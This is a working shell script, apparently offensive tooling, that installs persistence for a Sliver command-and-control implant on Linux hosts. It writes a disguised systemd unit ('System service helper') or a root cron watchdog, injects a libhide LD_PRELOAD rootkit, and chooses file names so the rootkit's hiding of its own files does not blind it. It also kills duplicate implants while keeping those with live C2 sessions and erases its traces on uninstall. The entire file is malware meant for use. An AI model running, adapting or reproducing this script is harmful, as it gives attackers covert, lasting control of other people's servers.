#!/bin/sh
# sliver_persist.sh v1.7 - Sliver 植入体持久化（systemd 常驻 或 cron 看门狗，二选一）
# 用法:
#   sh sliver_persist.sh [--bin /tmp/.sysupd] [--name sysupd] [--token TOKEN]
#                        [--method all|systemd|cron|uninstall] [--interval "*/2 * * * *"] [--dry-run]
# 修复史:
#   v1.1 判活用 /proc/<pid>/exe（禁 pgrep）+ LDHIDE_BYPASS + flock + 多实例收敛
#   v1.2 安装器同源修复（basename 判活/清理、flock 不被子进程继承、清扫遗留 pgrep cron）、sliver_uplink 同修
#   v1.3 libhide 兼容（真国 libhide.so 实测：cron 下 sh 载入 LD_PRELOAD=libhide.so 时，libc 内部 readdir
#        会把隐藏项抹掉 → dash 自己的 /proc/[0-9]*/exe glob 与 "sysupd" 路径全部失明）：
#        ① 脚本自举：LDHIDE_BYPASS!=1 时 LDHIDE_BYPASS=1 exec /bin/sh "$0" "$@"（bash/dash 通用）
#        ② 所有枚举改 $(ls /proc) / $(ls <dir>)（ls 是子进程，环境带 bypass；不依赖 shell glob）
#        ③ 所有路径/文件名/unit/锁/状态/日志不含 libhide HIDDEN_SUB 里的任何子串
#           （sysupd / adaptix / sliver / libhide / xmrig / kdw / poolrelay ...）
#           → /usr/local/lib/.g-<TOKEN>.sh、/etc/cron.d/sys-g-<TOKEN>、/run/.g-<TOKEN>.lock、
#             /var/lib/.g-<TOKEN>/、/var/log/.g-<TOKEN>.log、sys-g-<TOKEN>.service
#        ④ cron 行写成 `LDHIDE_BYPASS=1 <guard>`；guard 自己也有 ① 的自举
#        ⑤ 旧版路径（sys-sysupd.service / /usr/local/lib/.sysupd-guard.sh / /etc/cron.d/*sysupd*）在安装/卸载里一并清掉
#   v1.4: ① 自举只在 $0 是带 #! 的脚本文件时才 re-exec（sh -s / curl|sh 时 $0=/bin/sh 或 sh -> 会把 ELF 当脚本解析）
#         ② legacy guard/unit 名从 PROC 推（--name 带前导点时不再拼出 ..sysupd）
#         ③ 拉起植入体用 env -u LDHIDE_BYPASS（只去这一个变量，别丢 LD_PRELOAD）
#         ④ guard 与 systemd unit 显式注入 LD_PRELOAD（systemd 不读 /etc/environment；来源：安装会话 $LD_PRELOAD -> /etc/environment -> /usr/local/lib/libhide.so）
#   v1.5: ① 安装器自己也 export LD_PRELOAD（它 setsid 拉起的第一个植入体此前裸跑）
#         ② PRELOAD 逐项 -f 校验（失效路径会被 ld.so 每次往 stderr 喷错 -> cron 下进 syslog 泄露路径）
#         ③ legacy 候选补原始 LNAME 变体（--name .sysupd 时 v1.2 可能生成过 ..sysupd-guard.sh / sys-.sysupd.service）
#   v1.6: 卸载清干净 —— rm -rf state 目录、日志(.log/.log.guard)、锁(.lock/.ilock)；legacy 清扫范围扩到
#         其它 token 的 /var/lib/.g-* 、/var/log/.g-*.log* 、/run/.g-*.lock|ilock（之前只清 guard 脚本）
#   v1.7: 收敛「认识 sliver session」—— 实例若有 ESTABLISHED tcp socket 就受保护，只杀 idle 的重复；
#         探不到连接时安装器不动手、guard 连续 3 轮 (6min) 才回落 min-pid；--keep-pid <pid> 精确保留；
#         --reap-now 强制老行为；systemd 分支有活连接时只 enable 不 kill/restart；connprobe=0 显式写日志
set -u

# 自举：libhide 下 dash 的 libc glob/readdir 会在进程内把隐藏项抹掉，必须让解释器进程一启动就带 bypass
# 注意：必须在解析参数之前做，否则 "$@" 已被 shift 光，重入会丢参数
if [ "${LDHIDE_BYPASS:-}" != 1 ]; then
    LDHIDE_BYPASS=1
    export LDHIDE_BYPASS
    # 只对「本身是脚本」的 $0 做 re-exec：sh -s / curl|sh 时 $0 是 /bin/sh 或 sh，
    # exec /bin/sh "$0" 会把 ELF 当脚本解析 -> dash 报 Syntax error: word unexpected
    if [ -f "$0" ] && [ -r "$0" ] && [ "$(head -c 2 "$0" 2>/dev/null)" = "#!" ]; then
        exec /bin/sh "$0" "$@"
    fi
fi
export LDHIDE_BYPASS=1

BIN="${SLIVER_PERSIST_BIN:-/tmp/.sysupd}"
NAME="${SLIVER_PERSIST_NAME:-sysupd}"
TOKEN=""
METHOD="all"
INTERVAL="*/2 * * * *"
DRY=0
KEEP_PID=""
REAP_NOW=0
while [ $# -gt 0 ]; do
    case "$1" in
        --bin) BIN="$2"; shift 2 ;;
        --name) NAME="$2"; shift 2 ;;
        --token) TOKEN="$2"; shift 2 ;;
        --method) METHOD="$2"; shift 2 ;;
        --interval) INTERVAL="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        --keep-pid) KEEP_PID="$2"; shift 2 ;;
        --reap-now) REAP_NOW=1; shift ;;
        *) shift ;;
    esac
done

log() { echo "[sliver_persist] $*"; }
run() { if [ "$DRY" = 1 ]; then log "dry: $*"; else eval "$@ 8>&-"; fi; }   # 8>&-: 子进程别继承安装器锁 fd

if [ -z "$TOKEN" ]; then
    TOKEN=$( (hostname; date +%s; cat /proc/sys/kernel/random/uuid 2>/dev/null) | md5sum | cut -c1-8)
fi
TOKEN=$(printf '%s' "$TOKEN" | tr -cd 'A-Za-z0-9_-')
[ -n "$TOKEN" ] || TOKEN=deadbeef
case "${KEEP_PID:-}" in ''|*[!0-9]*) KEEP_PID="" ;; esac

PROC=$(basename "$BIN")
LNAME=${PROC#.}                       # 仅用于日志/说明

# 所有持久化产物都用中性名（不含 libhide 隐藏子串），cron 守护进程/非 bypass 的读者才看得见
UNIT="sys-g-${TOKEN}.service"
UNIT_PATH="/etc/systemd/system/$UNIT"
# 旧版(v1.1/v1.2)产物名按 PROC 推导（--name 带前导点时会拼出 ..sysupd 这种错名，见 v1.4 修复）
LEGACY_UNIT="sys-${PROC#.}.service"
LEGACY_UNIT_PATH="/etc/systemd/system/$LEGACY_UNIT"
CRON_PATH="/etc/cron.d/sys-g-${TOKEN}"
GUARD_PATH="/usr/local/lib/.g-${TOKEN}.sh"
LEGACY_GUARD_PATH="/usr/local/lib/.${PROC#.}-guard.sh"

# libhide 隐藏层是 LD_PRELOAD 下发的：PAM 登录 shell/cron 有，systemd 树没有。
# 安装时把它捞出来（C2 会话树里的 $LD_PRELOAD -> /etc/environment -> 固定路径兜底），guard/unit 显式带下去。
PRELOAD="${LD_PRELOAD:-}"
if [ -z "$PRELOAD" ]; then
    PRELOAD=$(grep -h '^LD_PRELOAD=' /etc/environment 2>/dev/null | head -n 1 | cut -d= -f2-)
fi
if [ -z "$PRELOAD" ] && [ -f /usr/local/lib/libhide.so ]; then
    PRELOAD=/usr/local/lib/libhide.so
fi
# 逐项校验存在性（值可能多路径、也可能指向已删的 so）：失效路径会被 ld.so 每次启动往 stderr 喷
# "ERROR: ld.so: object ... cannot be preloaded ... ignored."，cron 下会进 mail/syslog -> 把路径泄露进日志
_pl_ok=""
for _pl_tok in $PRELOAD; do
    [ -f "$_pl_tok" ] && _pl_ok="$_pl_ok $_pl_tok"
done
PRELOAD=${_pl_ok# }
# 安装器自己也要 export：它直接 setsid 拉起第一个植入体（guard 只负责之后的）——不 export 这个首实例就裸跑
[ -n "$PRELOAD" ] && export LD_PRELOAD="$PRELOAD"
STATE_DIR="/var/lib/.g-${TOKEN}"
STATE_FILE="$STATE_DIR/state"
LOG="/var/log/.g-${TOKEN}.log"
LOCK_PATH="/run/.g-${TOKEN}.lock"
INSTALL_LOCK="/run/.g-${TOKEN}.ilock"

# 判活/杀进程统一按 /proc/<pid>/exe 的 basename（忽略被改写的 comm/argv；exe 被删 readlink 带 " (deleted)"）
# 枚举一律用 ls（子进程带 bypass），不用 shell glob —— libhide 下 dash 的 glob 会漏掉隐藏 pid
is_running() {
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)") return 0 ;;
        esac
    done
    return 1
}

count_implants() {
    _n=0
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)") _n=$((_n + 1)) ;;
        esac
    done
    echo "$_n"
}

# 多实例收敛：留 1 个，其余 kill -9（跨路径视为同一 agent）
# 该实例是否挂着到 C2 的活连接（ESTABLISHED tcp socket）。
# 必须跑在带 LDHIDE_BYPASS=1 的进程里：libhide 会把 /proc/<pid>/fd 目录整个藏掉、并删掉 /proc/net/tcp 里隐藏 socket 的行。
_conn_ok() {
    _cp=$1
    _ins=""
    for _f in $(ls "/proc/$_cp/fd" 2>/dev/null); do
        _l=$(readlink "/proc/$_cp/fd/$_f" 2>/dev/null) || continue
        case "$_l" in
            socket:\[*) _i=${_l#socket:[}; _i=${_i%]}; _ins="$_ins $_i " ;;
            socket:*) _i=${_l#socket:}; _i=${_i#\[}; _i=${_i%\]}; _ins="$_ins $_i " ;;
        esac
    done
    [ -n "$_ins" ] || return 1
    for _mt in /proc/net/tcp /proc/net/tcp6; do
        [ -r "$_mt" ] || continue
        while read -r _sl _la _ra _st _q _tr _rt _uid _to _ino _rest; do
            [ "$_st" = "01" ] || continue
            case "$_ins" in *" $_ino "*) return 0 ;; esac
        done < "$_mt"
    done
    return 1
}

has_conn_instance() {
    [ "$KEEP_PID" != "" ] && return 1
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                _conn_ok "$_p" && return 0 ;;
        esac
    done
    return 1
}

# 老行为：留最小 pid、其余 kill -9（仅 --reap-now 或 guard 连续 3 轮探不到连接时用）
reap_force() {
    _keep=""
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                [ "$_p" = "$$" ] && continue
                [ "$_p" = "$PPID" ] && continue
                if [ -z "$_keep" ]; then
                    _keep="$_p"
                else
                    kill -9 "$_p" 2>/dev/null
                fi ;;
        esac
    done
}

# 收敛：① --keep-pid 指定者无条件保留 ② 有活连接的实例受保护，只杀 idle 的重复
#       ③ 一个连接都探不到 -> 安装器不动手（留给 guard 连续 3 轮兜底）；--reap-now 强制老行为
reap_implants() {
    _all=""
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                [ "$_p" = "$$" ] && continue
                [ "$_p" = "$PPID" ] && continue
                _all="$_all $_p" ;;
        esac
    done
    [ -n "$_all" ] || return 0
    if [ "$REAP_NOW" = 1 ]; then
        reap_force
        log "reap mode=force(--reap-now) all=$(echo $_all)"
        return 0
    fi
    if [ -n "$KEEP_PID" ]; then
        case " $_all " in
            *" $KEEP_PID "*)
                for _p in $_all; do
                    [ "$_p" = "$KEEP_PID" ] && continue
                    kill -9 "$_p" 2>/dev/null
                done
                log "reap mode=keep-pid keep=$KEEP_PID all=$(echo $_all)"
                return 0 ;;
            *)
                log "reap keep-pid=$KEEP_PID not-running all=$(echo $_all)"
                KEEP_PID="" ;;
        esac
    fi
    _conn=""
    for _p in $_all; do
        _conn_ok "$_p" && _conn="$_conn $_p"
    done
    if [ -n "$_conn" ]; then
        for _p in $_all; do
            case " $_conn " in *" $_p "*) continue ;; esac
            kill -9 "$_p" 2>/dev/null
        done
        log "reap mode=conn keep=$(echo $_conn) all=$(echo $_all)"
    else
        log "reap connprobe=0 fallback=defer(installer) all=$(echo $_all)"
    fi
}

# 全杀（卸载 / systemd 重启前用）
kill_implant() {
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                [ "$_p" = "$$" ] && continue
                [ "$_p" = "$PPID" ] && continue
                kill -9 "$_p" 2>/dev/null ;;
        esac
    done
}

# 清扫遗留看门狗：旧内联 pgrep cron / 其它 token 的 cron / sys-g-* / 旧 guard / 旧 unit
purge_legacy() {
    for _d in /etc/cron.d /var/spool/cron/crontabs; do
        for _c in $(ls "$_d" 2>/dev/null); do
            _cf="$_d/$_c"
            [ -f "$_cf" ] || continue
            [ "$_cf" = "$CRON_PATH" ] && continue
            case "$_c" in
                sys-g-*) run "rm -f '$_cf'"; log "legacy-cron-removed $_cf"; continue ;;
            esac
            if grep -qF "$PROC" "$_cf" 2>/dev/null || grep -qF -- "--guard" "$_cf" 2>/dev/null; then
                run "rm -f '$_cf'"
                log "legacy-cron-removed $_cf"
            fi
        done
    done
    if [ -f /etc/crontab ] && { grep -qF "$PROC" /etc/crontab 2>/dev/null || grep -qF "$GUARD_PATH" /etc/crontab 2>/dev/null; }; then
        run "cp -f /etc/crontab '/etc/crontab.sliver-bak.$TOKEN'"
        run "grep -vF '$PROC' '/etc/crontab.sliver-bak.$TOKEN' > /etc/crontab"
        log "legacy-cron-removed /etc/crontab"
    fi
    for _lg in "/usr/local/lib/.${PROC#.}-guard.sh" "/usr/local/lib/.${NAME#.}-guard.sh" "/usr/local/lib/.${NAME}-guard.sh" "$LEGACY_GUARD_PATH"; do
        if [ -f "$_lg" ]; then
            run "rm -f '$_lg'"
            log "legacy-guard-removed $_lg"
        fi
    done
    for _lu in "sys-${PROC#.}.service" "sys-${NAME#.}.service" "sys-${NAME}.service" "$LEGACY_UNIT"; do
        _lup="/etc/systemd/system/$_lu"
        if [ -f "$_lup" ]; then
            run "systemctl disable --now '$_lu' >/dev/null 2>&1"
            run "rm -f '$_lup'"
            log "legacy-unit-removed $_lu"
        fi
    done

    # 其它 token 的 systemd unit（重装换 token 后旧 unit 仍 enabled + Restart=always → 多实例并行）
    for _gu in $(ls /etc/systemd/system 2>/dev/null); do
        case "$_gu" in
            sys-g-*.service)
                [ "/etc/systemd/system/$_gu" = "$UNIT_PATH" ] && continue
                run "systemctl disable --now '$_gu' >/dev/null 2>&1"
                run "rm -f '/etc/systemd/system/$_gu'"
                log "legacy-unit-removed $_gu" ;;
        esac
    done
    for _gw in $(ls /etc/systemd/system/multi-user.target.wants 2>/dev/null); do
        case "$_gw" in
            sys-g-*.service)
                [ "$_gw" = "$UNIT" ] && continue
                run "rm -f '/etc/systemd/system/multi-user.target.wants/$_gw'" ;;
        esac
    done
    # 其它 token 的同族残留：guard 脚本 / state 目录 / 日志 / 锁（只留当前的）
    for _g in $(ls -a /usr/local/lib 2>/dev/null); do
        case "$_g" in
            .g-*.sh)
                _gp="/usr/local/lib/$_g"
                [ "$_gp" = "$GUARD_PATH" ] && continue
                run "rm -f '$_gp'" ;;
        esac
    done
    for _sd in $(ls -a /var/lib 2>/dev/null); do
        case "$_sd" in
            .g-*)
                _sdp="/var/lib/$_sd"
                [ "$_sdp" = "$STATE_DIR" ] && continue
                run "rm -rf '$_sdp'" ;;
        esac
    done
    for _lf in $(ls -a /var/log 2>/dev/null); do
        case "$_lf" in
            .g-*.log|.g-*.log.guard)
                _lfp="/var/log/$_lf"
                [ "$_lfp" = "$LOG" ] && continue
                run "rm -f '$_lfp'" ;;
        esac
    done
    for _lk in $(ls -a /run 2>/dev/null); do
        case "$_lk" in
            .g-*.lock|.g-*.ilock)
                _lkp="/run/$_lk"
                [ "$_lkp" = "$LOCK_PATH" ] && continue
                run "rm -f '$_lkp'" ;;
        esac
    done
}

if [ "$METHOD" = "uninstall" ]; then
    run "systemctl disable --now '$UNIT' >/dev/null 2>&1"
    run "rm -f '$UNIT_PATH'"
    if [ "$DRY" = 1 ]; then log "dry: purge guard/cron/legacy"; else purge_legacy; fi
    if [ "$DRY" != 1 ]; then
        rm -f "$GUARD_PATH" "$CRON_PATH"
        # 卸载后不留痕迹：state 目录（含 bin 路径） / 日志 / 锁文件（/run 重启会清，/var 不会）
        rm -rf "$STATE_DIR"
        rm -f "$LOG" "$LOG.guard" "$LOCK_PATH" "$INSTALL_LOCK"
    fi
    run "systemctl daemon-reload >/dev/null 2>&1"
    if [ "$DRY" = 1 ]; then log "dry: kill $PROC (all paths)"; else kill_implant; fi
    log "uninstalled unit=$UNIT cron=$CRON_PATH guard=$GUARD_PATH"
    exit 0
fi

# 安装器互斥：并发/重入（autofill 在 agent 重连时会重跑）直接退出
if command -v flock >/dev/null 2>&1; then
    if ( exec 8>"$INSTALL_LOCK" ) 2>/dev/null; then
        exec 8>"$INSTALL_LOCK"
        flock -n 8 || { log "busy: another install holds $INSTALL_LOCK"; exit 0; }
    fi
fi

if [ ! -f "$BIN" ]; then
    log "bin-missing $BIN"
    exit 1
fi
[ -x "$BIN" ] || chmod 700 "$BIN" 2>/dev/null

HAVE_SYSTEMD=0
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
    HAVE_SYSTEMD=1
fi

USED_SYSTEMD=0
if [ "$HAVE_SYSTEMD" = 1 ] && [ "$METHOD" != "cron" ]; then
    USED_SYSTEMD=1
    if [ "$DRY" = 1 ]; then
        log "dry: write $UNIT_PATH"
    else
        mkdir -p "$STATE_DIR" 2>/dev/null
        UENV=""
        [ -n "$PRELOAD" ] && UENV="Environment=LD_PRELOAD=$PRELOAD"
        cat > "$UNIT_PATH" <<EOF
[Unit]
Description=System service helper
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
$UENV
ExecStart=$BIN
Restart=always
RestartSec=10
Nice=10
OOMScoreAdjust=-600
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF
        chmod 644 "$UNIT_PATH"
    fi
    purge_legacy
    run "systemctl daemon-reload >/dev/null 2>&1"
    SKIP_RESTART=0
    if [ "$DRY" != 1 ]; then
        if [ "$REAP_NOW" = 1 ]; then
            kill_implant
        elif [ -n "$KEEP_PID" ] || has_conn_instance; then
            # 有挂 session 的实例（或 --keep-pid）：保住旧 session，不杀不重启，只 enable
            SKIP_RESTART=1
            log "systemd preserve existing instance (keep-pid=$KEEP_PID)"
        else
            kill_implant
        fi
    fi
    run "systemctl enable '$UNIT' >/dev/null 2>&1"
    [ "$SKIP_RESTART" = 1 ] || run "systemctl restart '$UNIT' >/dev/null 2>&1"
    log "systemd unit=$UNIT"
else
    purge_legacy
    if [ "$DRY" != 1 ]; then
        reap_implants
        if ! is_running; then
            # 8>&- : 别让植入体继承安装器锁 fd（否则锁永不释放，后续安装全被判 busy）
            # env -u LDHIDE_BYPASS: 只去这一个变量（隐藏层 LD_PRELOAD 要留着），别用 env -i
            (setsid nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 8>&- &) 2>/dev/null || (nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 8>&- &)
        fi
        log "nohup-start cnt=$(count_implants)"
    else
        log "dry: reap + start $BIN"
    fi
fi

# 只在没用 systemd 常驻时写 cron 看门狗（原先 all 会两套都装，双份拉起）
if [ "$USED_SYSTEMD" != 1 ] && [ "$METHOD" != "systemd" ]; then
    if [ "$DRY" = 1 ]; then
        log "dry: write $GUARD_PATH + $CRON_PATH"
    else
        mkdir -p /etc/cron.d /usr/local/lib 2>/dev/null
        cat > "$GUARD_PATH" <<EOF
#!/bin/sh
BIN='$BIN'
NAME='$PROC'
LOG='$LOG'
LOCK='$LOCK_PATH'
KEEP='$KEEP_PID'
DEFER='/run/.g-${TOKEN}.defer'
# libhide 自举：cron 下 sh 载入 LD_PRELOAD=libhide.so 时，进程内 libc glob 会把 /proc 隐藏项抹掉 -> 先带 bypass 重入
if [ "\${LDHIDE_BYPASS:-}" != 1 ]; then
    LDHIDE_BYPASS=1
    export LDHIDE_BYPASS
    if [ -f "\$0" ] && [ -r "\$0" ]; then exec /bin/sh "\$0" "\$@"; fi
fi
export LDHIDE_BYPASS=1
# libhide 隐藏层（cron 树/ systemd 树默认不读 /etc/environment -> 安装器已显式记下）
[ -n '$PRELOAD' ] && export LD_PRELOAD='$PRELOAD'
if command -v flock >/dev/null 2>&1; then
    exec 9>"\$LOCK"
    flock -n 9 || exit 0
fi
all=""
# 用 ls 枚举（子进程带 bypass），不用 shell glob
for p in \$(ls /proc 2>/dev/null); do
    case "\$p" in ''|*[!0-9]*) continue ;; esac
    t=\$(readlink "/proc/\$p/exe" 2>/dev/null) || continue
    b=\${t##*/}
    case "\$b" in
        "\$NAME"|"\$NAME (deleted)")
            [ "\$p" = "\$\$" ] && continue
            all="\$all \$p" ;;
    esac
done
# 逐个探活连接（ESTABLISHED tcp socket），挂了 session 的实例受保护
conn=""
for p in \$all; do
    ins=""
    for f in \$(ls "/proc/\$p/fd" 2>/dev/null); do
        l=\$(readlink "/proc/\$p/fd/\$f" 2>/dev/null) || continue
        case "\$l" in socket:*) i=\${l#socket:}; i=\${i#\\[}; i=\${i%\\]}; ins="\$ins \$i " ;; esac
    done
    [ -n "\$ins" ] || continue
    hit=0
    for mt in /proc/net/tcp /proc/net/tcp6; do
        [ -r "\$mt" ] || continue
        while read -r sl la ra st q tr rt uid to ino rest; do
            [ "\$st" = "01" ] || continue
            case "\$ins" in *" \$ino "*) hit=1; break ;; esac
        done < "\$mt"
        [ "\$hit" = 1 ] && break
    done
    [ "\$hit" = 1 ] && conn="\$conn \$p"
done
if [ -n "\$KEEP" ]; then
    case " \$all " in
        *" \$KEEP "*)
            for p in \$all; do [ "\$p" = "\$KEEP" ] && continue; kill -9 "\$p" 2>/dev/null; done
            echo "\$(date +%s) conn=\$(echo \$conn) keep-pid=\$KEEP all=\$(echo \$all)" >> "\$LOG.guard"
            exit 0 ;;
    esac
fi
if [ -n "\$conn" ]; then
    for p in \$all; do
        case " \$conn " in *" \$p "*) continue ;; esac
        kill -9 "\$p" 2>/dev/null
    done
    rm -f "\$DEFER"
    echo "\$(date +%s) conn=\$(echo \$conn) all=\$(echo \$all) killed_idle" >> "\$LOG.guard"
    exit 0
fi
if [ -n "\$all" ]; then
    n=\$(cat "\$DEFER" 2>/dev/null || echo 0)
    case "\$n" in ''|*[!0-9]*) n=0 ;; esac
    n=\$((n + 1))
    echo "\$n" > "\$DEFER"
    if [ "\$n" -lt 3 ]; then
        echo "\$(date +%s) connprobe=0 defer=\$n all=\$(echo \$all)" >> "\$LOG.guard"
        exit 0
    fi
    rm -f "\$DEFER"
    keep=""
    for p in \$all; do if [ -z "\$keep" ]; then keep="\$p"; else kill -9 "\$p" 2>/dev/null; fi; done
    echo "\$(date +%s) connprobe=0 fallback=minpid keep=\$keep" >> "\$LOG.guard"
    exit 0
fi
rm -f "\$DEFER"
[ -x "\$BIN" ] || exit 0
echo "\$(date +%s) start" >> "\$LOG.guard"
# 9>&- : 别让植入体继承 guard 锁 fd（否则锁被植入体一直握着，guard 之后每次都在 flock 处 exit 0）
# env -u LDHIDE_BYPASS: 子 shell 不该继承 bypass（隐藏层要留着），只去这一个变量
if command -v setsid >/dev/null 2>&1; then
    setsid nohup env -u LDHIDE_BYPASS "\$BIN" >>"\$LOG" 2>&1 </dev/null 9>&- &
else
    nohup env -u LDHIDE_BYPASS "\$BIN" >>"\$LOG" 2>&1 </dev/null 9>&- &
fi
EOF
        chmod 700 "$GUARD_PATH"
        printf '%s root LDHIDE_BYPASS=1 %s >/dev/null 2>&1\n' "$INTERVAL" "$GUARD_PATH" > "$CRON_PATH"
        chmod 644 "$CRON_PATH"
    fi
    log "cron=$CRON_PATH guard=$GUARD_PATH"
fi

if [ "$DRY" != 1 ]; then
    mkdir -p "$STATE_DIR" 2>/dev/null
    printf 'token=%s\nunit=%s\ncron=%s\nbin=%s\ntoken_seed=%s\n' "$TOKEN" "$UNIT" "$CRON_PATH" "$BIN" "$NAME" > "$STATE_FILE"
    chmod 600 "$STATE_FILE" 2>/dev/null
    # 收尾再 reaper 一次（cron 路径下 guard 几分钟后才跑；这里立刻收敛）
    [ "$USED_SYSTEMD" = 1 ] || reap_implants
    log "done token=$TOKEN cnt=$(count_implants)"
fi
exec 8>&- 2>/dev/null || true
